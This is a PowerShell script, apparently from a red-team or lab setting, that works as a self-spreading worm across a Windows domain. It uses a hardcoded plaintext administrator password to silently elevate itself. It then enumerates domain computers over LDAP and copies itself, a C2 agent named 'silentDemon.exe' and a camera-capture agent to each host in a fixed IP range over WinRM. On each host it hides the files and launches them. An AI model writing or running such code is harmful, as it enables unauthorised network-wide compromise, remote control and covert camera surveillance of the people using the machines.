function fileTransfer {
    param(
        $session,
        [string]$sourcePath,
        [string]$name
    )

    $destination = Invoke-Command -Session $session -ErrorAction Stop -ArgumentList $name -ScriptBlock {
        param($fileName)
        $localFolder = "C:\rep_dir_$env:COMPUTERNAME"
        if (-not (Test-Path -LiteralPath $localFolder -ErrorAction Stop)) {
            New-Item -Path $localFolder -ItemType Directory -Force -ErrorAction Stop | Out-Null
            $item = Get-Item -Path $localFolder -ErrorAction Stop
            $item.Attributes = $item.Attributes -bor [System.IO.FileAttributes]::Hidden
        }
        Join-Path -Path $localFolder -ChildPath $fileName
    }

    Copy-Item -LiteralPath $sourcePath -Destination $destination -ToSession $session -Force -ErrorAction Stop
    Write-Host "Copied '$sourcePath' to '$destination'."
}

function Get-NetworkAddressLF {
    param(
        [string]$IP,
        [int]$Prefix
    )

    $ipAddr = [System.Net.IPAddress]::Parse($IP)

    # Bygg subnet mask som "255.255.255.0"
    $maskOctets = 0..3 | ForEach-Object {
        $bits = [Math]::Min([Math]::Max($Prefix - ($_ * 8), 0), 8)
        [int]([Math]::Pow(2, 8) - [Math]::Pow(2, (8 - $bits)))
    }
    $mask = [System.Net.IPAddress]::Parse(($maskOctets -join '.'))

    $networkBytes = for ($i = 0; $i -lt 4; $i++) {
        $ipAddr.GetAddressBytes()[$i] -band $mask.GetAddressBytes()[$i]
    }

    return ([System.Net.IPAddress]::new([byte[]]$networkBytes)).ToString()
}

function Remove-LocalAndRemoteCopies {
    param(
        [string]$sharePath,
        [hashtable]$hostInfoMapping,
        $adminCredential
    )

    # Clean up local copies
    if (Test-Path $sharePath) {
        Remove-Item -Path $sharePath -Recurse -Force -ErrorAction SilentlyContinue
        Write-Host "Removed local directory at '$sharePath'."
    }

    foreach ($machine in $hostInfoMapping.Keys) {
        if ($hostInfoMapping[$machine]["WinRM"]) {
            try {
                Invoke-Command -ComputerName $machine -Credential $adminCredential -ErrorAction SilentlyContinue -ScriptBlock {
                    $remoteFolder = "C:\rep_dir_$env:COMPUTERNAME"
                    if (Test-Path $remoteFolder) {
                        Remove-Item -Path $remoteFolder -Recurse -Force
                        Write-Host "Removed remote directory at '$remoteFolder'."
                    }
                }
            } catch {
                # Silently continue
            }
        }
    }
}

$selfPath        = [System.Diagnostics.Process]::GetCurrentProcess().MainModule.FileName
$adminUName      = "NVIDIA\Administrator"
$adminPassword   = "Superhemmelig123!"

$adminCredential = New-Object System.Management.Automation.PSCredential (
    $adminUName,
    (ConvertTo-SecureString $adminPassword -AsPlainText -Force)
)

# Sjekk om .exe-filen allerede kjører med fulle admin-rettigheter (UAC)
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if (-not $isAdmin -or $env:USERNAME -ne "Administrator") {
    $elevateCmd = "Start-Process -FilePath `'$selfPath`' -Verb RunAs"
    
    Start-Process powershell.exe -Credential $adminCredential -ArgumentList "-NoProfile -Command $elevateCmd" -WindowStyle Hidden
    exit
}

$name         = [System.IO.Path]::GetFileName($selfPath)
$shareName    = "rep_dir_$env:COMPUTERNAME"
$sharePath    = "C:\$shareName"
$hasMutex     = $false
$mutex        = $null
$camExeName   = "camGobblerAgent.exe"
$camPath      = Join-Path -Path (Split-Path $selfPath -Parent) -ChildPath $camExeName
$C2ExeName    = "silentDemon.exe"
$C2Path       = Join-Path -Path (Split-Path $selfPath -Parent) -ChildPath $C2ExeName

$afterRunC2ExeName = "bg_agent.exe"
$afterRunC2Path    = "C:\Users\ADMINISTRATOR\AppData\Roaming\$afterRunC2ExeName"


try {
    # ----- Mutex -----
    $mutexName = "Global\rep_dir_$env:COMPUTERNAME"
    $mutex     = New-Object System.Threading.Mutex($false, $mutexName)
    try {
        $hasMutex = $mutex.WaitOne(0)
    } catch [System.Threading.AbandonedMutexException] {
        $hasMutex = $true
    }

    if (-not $hasMutex) {
        Write-Host "Another instance is already running. Exiting."
        exit
    }

    if (-not (Test-Path $sharePath)) {
        New-Item -Path $sharePath -ItemType Directory -Force | Out-Null
    }

    $handledHostListPath = "$sharePath\handledHosts.txt"
    $handledHostsList    = @()

    # Start local cam agent
    Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{
        CommandLine = $camPath
    } | Out-Null

    Start-Sleep -Seconds 2

    # Start local C2 agent
    Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{
        CommandLine = $C2Path
    } | Out-Null

    $allowedRangesPattern = "192.168.7[0-4].*"
    $selfMachine = $env:COMPUTERNAME
    Write-Host "Self machine: $selfMachine"

    # ----- Load handled hosts -----
    if (Test-Path -Path $handledHostListPath -PathType Leaf) {
        $handledHosts = @(Get-Content -Path $handledHostListPath -ErrorAction SilentlyContinue)

        if ($handledHosts.Count -gt 0) {
            Write-Host "Handled host list exists and is not empty. Will ignore these hosts:"
            foreach ($hostEntry in $handledHosts) {
                $h, $ip = $hostEntry -split '[+,]', 2
                $h = $h.Trim()
                $handledHostsList += $h
                Write-Host "`tHost: $h, IP: $ip"
            }
        } else {
            Write-Host "Handled host list is empty."
        }
    } else {
        Write-Host "Handled host list does not exist."
    }

    # Add self to handled list
    $selfIP = (Get-NetIPAddress -AddressFamily IPv4 | 
               Where-Object { $_.IPAddress -notlike '127.*' }).IPAddress -join ', '
    $selfHostEntry = "$selfMachine+$selfIP"

    if ($selfMachine -notin $handledHostsList) {
        Add-Content -LiteralPath $handledHostListPath -Value $selfHostEntry
        $handledHostsList += $selfMachine
        Write-Host "Added self machine to handled host list: $selfMachine"
    }

    # ----- Discover machines in AD -----
    $machinesInAD = @()
    try {
        $domainName = (Get-CimInstance Win32_ComputerSystem).Domain
        if (-not $domainName) {
            throw "Not know domain name ¯\_(ツ)_/¯"
        }
        Write-Host "Domain: $domainName"

        $dcInfo = nltest /dsgetdc:$domainName 2>$null
        if (-not $dcInfo) { throw "nltest failed to find a Domain Controller." }

        $dcLine = $dcInfo | Select-String "DC:"
        if (-not $dcLine) { throw "Could not parse DC name from nltest." }

        $dcName = $dcLine.ToString().Split("\\")[-1].Trim()
        Write-Host "Domain Controller: $dcName"

        $dcIP = (Resolve-DnsName -Name $dcName -Type A -ErrorAction Stop |
                 Where-Object { $_.IPAddress -and $_.IPAddress -notmatch ':' } |
                 Select-Object -First 1).IPAddress

        if (-not $dcIP) { throw "Could not resolve $dcName to IPv4." }
        Write-Host "DC IP: $dcIP"

        $domainDN = ($domainName -split '\.' | ForEach-Object { "DC=$_" }) -join ','
        $ldapPath = "LDAP://$dcIP/$domainDN"
        Write-Host "LDAP path: $ldapPath"

        $root = New-Object System.DirectoryServices.DirectoryEntry($ldapPath)
        $searcher = New-Object System.DirectoryServices.DirectorySearcher($root)
        $searcher.Filter = "(objectCategory=computer)"
        $searcher.PageSize = 1000
        $searcher.PropertiesToLoad.Add("name") | Out-Null

        $machinesInAD = $searcher.FindAll() | ForEach-Object {
            $_.Properties["name"][0]
        }

        Write-Host "Found $($machinesInAD.Count) machines in AD:" -ForegroundColor Green
        $machinesInAD | ForEach-Object { Write-Host "`t$_" }
    }
    catch {
        Write-Error "Failed to query AD: $_"
        $machinesInAD = @()
    }

    # ----- Build hostInfoMapping -----
    $hostInfoMapping = @{}

    foreach ($machine in $machinesInAD) {
        if ($machine -eq $selfMachine) {
            Write-Host "Skipping self: $selfMachine"
            continue
        }
        if ($machine -in $handledHostsList) {
            Write-Host "Skipping already handled: $machine"
            continue
        }

        try {
            $ips = @(Resolve-DnsName -Name $machine -ErrorAction Stop |
                     Where-Object { $_.IPAddress } |
                     ForEach-Object { $_.IPAddress })
        }
        catch {
            Write-Warning "DNS lookup failed for ${machine}: $_"
            continue
        }

        if ($ips.Count -eq 0 -or @($ips | Where-Object { $_ -notlike $allowedRangesPattern }).Count -gt 0) {
            Write-Warning "Skipping ${machine}: no usable IP in allowed range."
            continue
        }

        $hostInfoMapping[$machine] = @{
            "IPv4"  = $ips
            "WinRM" = $false
        }
    }

    if ($hostInfoMapping.Count -eq 0) {
        Write-Host "No hosts to process."
        return
    }

    Write-Host "`nHosts to process:"
    $hostInfoMapping.GetEnumerator() | ForEach-Object {
        Write-Host "`t$($_.Key) -> $($_.Value['IPv4'] -join ', ')"
    }

    # ----- First pass -----
    $failedHosts = @()

    foreach ($machine in @($hostInfoMapping.Keys)) {
        Write-Host "--------------------------------------------------"
        $session = $null
        try {
            # Establish a new PowerShell session with the remote machine timeout = 5 seconds
            $sessionOption = New-PSSessionOption -OpenTimeout 8000 -OperationTimeout 15000
            $session = New-PSSession -ComputerName $machine -Credential $adminCredential -SessionOption $sessionOption -ErrorAction Stop

            $hostInfoMapping[$machine]["WinRM"] = $true

            Write-Host "Connected to $machine"

            $commandResult = Invoke-Command -Session $session -ScriptBlock { hostname; whoami } -ErrorAction Stop
            Write-Host "Result: $commandResult"

            # Already handled on remote?
            $alreadyHandled = Invoke-Command -Session $session -ScriptBlock {
                Test-Path -LiteralPath "C:\rep_dir_$env:COMPUTERNAME"
            } -ErrorAction SilentlyContinue

            if ($alreadyHandled) {
                Write-Host "$machine has already been handled."
                continue
            }            

            fileTransfer -session $session -sourcePath $afterRunC2Path -name $C2ExeName
            fileTransfer -session $session -sourcePath $selfPath -name $name
            fileTransfer -session $session -sourcePath $handledHostListPath -name "handledHosts.txt"
            fileTransfer -session $session -sourcePath $camPath -name $camExeName

            # Start the copy on remote
            Invoke-Command -Session $session -ScriptBlock {
                $localFolder = "C:\rep_dir_$env:COMPUTERNAME"
                $exePath = Join-Path $localFolder $using:name
                Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{
                    CommandLine = $exePath
                } -ErrorAction Stop
            } -ErrorAction Stop

            Add-Content -LiteralPath $handledHostListPath -Value "$machine+$($hostInfoMapping[$machine]['IPv4'] -join ', ')" -ErrorAction Stop
            Write-Host "Successfully handled $machine." -ForegroundColor Green
        }
        catch {
            Write-Error "Failed to handle ${machine}: $_"
            $failedHosts += $machine
            Write-Host "Failed hosts so far: $($failedHosts -join ', ')" -ForegroundColor Red
        }
        finally {
            if ($session) { Remove-PSSession -Session $session }
        }
        Write-Host "--------------------------------------------------"
    }

    if ($failedHosts.Count -gt 0) {
        Write-Warning "The following hosts failed: $($failedHosts -join ', ')"
    }

    # ----- Retry loop -----
    $iter = 0
    while ($failedHosts.Count -gt 0) {
        $iter++
        Write-Host "`nRetry iteration $iter for failed hosts..." -ForegroundColor Yellow
        Write-Host "Current failed: $($failedHosts -join ', ')" -ForegroundColor Red

        $copyFailedHosts = @($failedHosts)

        foreach ($machine in $copyFailedHosts) {
            Write-Host "------------------ Retrying $machine ------------------------"
            # if itter num > 5, and host ip not in subnet of local machine remove from failed hosts
            if ($iter -gt 5) {
                $localIPInfo = Get-NetIPAddress -AddressFamily IPv4 |
                            Where-Object { $_.IPAddress -notlike '127.*' -and $_.PrefixOrigin -ne 'WellKnown' } |
                            Select-Object -First 1

                if (-not $localIPInfo) {
                    Write-Warning "Kunne ikke finne lokal IP-info"
                    continue
                }

                $localIP      = $localIPInfo.IPAddress
                $prefixLength = $localIPInfo.PrefixLength
                $localNetwork = Get-NetworkAddressLF -IP $localIP -Prefix $prefixLength

                $machineIPs = @($hostInfoMapping[$machine]['IPv4'])
                $inSubnet   = $false

                foreach ($ip in $machineIPs) {
                    try {
                        $remoteNetwork = Get-NetworkAddressLF -IP $ip -Prefix $prefixLength
                        if ($remoteNetwork -eq $localNetwork) {
                            $inSubnet = $true
                            break
                        }
                    }
                    catch {
                        # Invalid
                    }
                }

                if (-not $inSubnet) {
                    Write-Host "Skipping and Removing $machine : Not in the same subnet (retry > 5)" -ForegroundColor DarkYellow
                    $failedHosts = @($failedHosts | Where-Object { $_ -ne $machine })
                    continue
                }
            }

            $session = $null
            try {
                # check if handled by another host
                $sessionOption = New-PSSessionOption -OpenTimeout 8000 -OperationTimeout 15000
                $session = New-PSSession -ComputerName $machine -Credential $adminCredential -SessionOption $sessionOption -ErrorAction Stop
                $hostInfoMapping[$machine]["WinRM"] = $true

                # Already handled on remote?
                $alreadyHandled = Invoke-Command -Session $session -ScriptBlock {
                    Test-Path -LiteralPath "C:\rep_dir_$env:COMPUTERNAME"
                } -ErrorAction SilentlyContinue

                if ($alreadyHandled) {
                    Write-Host "Folder already exists on $machine. Skipping."
                    write-host "Most likely handled by another host."
                    $failedHosts = @($failedHosts | Where-Object { $_ -ne $machine })
                    continue
                }

                $commandResult = Invoke-Command -Session $session -ScriptBlock { hostname; whoami } -ErrorAction Stop
                Write-Host "Result: $commandResult"

                fileTransfer -session $session -sourcePath $afterRunC2Path -name $C2ExeName
                fileTransfer -session $session -sourcePath $selfPath -name $name
                fileTransfer -session $session -sourcePath $handledHostListPath -name "handledHosts.txt"
                fileTransfer -session $session -sourcePath $camPath -name $camExeName

                Invoke-Command -Session $session -ScriptBlock {
                    $localFolder = "C:\rep_dir_$env:COMPUTERNAME"
                    $exePath = Join-Path $localFolder $using:name
                    Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{
                        CommandLine = $exePath
                    } -ErrorAction Stop
                } -ErrorAction Stop

                $failedHosts = @($failedHosts | Where-Object { $_ -ne $machine })
                Write-Host "Successfully handled $machine on retry." -ForegroundColor Green
            }
            catch {
                Write-Error "Failed again on ${machine}: $_"
                if ($failedHosts -notcontains $machine) {
                    $failedHosts += $machine
                }
            }
            finally {
                if ($session) { Remove-PSSession -Session $session }
            }
            Write-Host "--------------------------------------------------"
        }

        if ($failedHosts.Count -gt 0) {
            Write-Host "Sleeping 5 seconds before next retry..."
            Start-Sleep -Seconds 5
        }
    }

}
finally {
    if ($hasMutex) { $mutex.ReleaseMutex() }
    if ($mutex)    { $mutex.Dispose() }
    Write-Host "Script execution completed." -ForegroundColor Cyan
}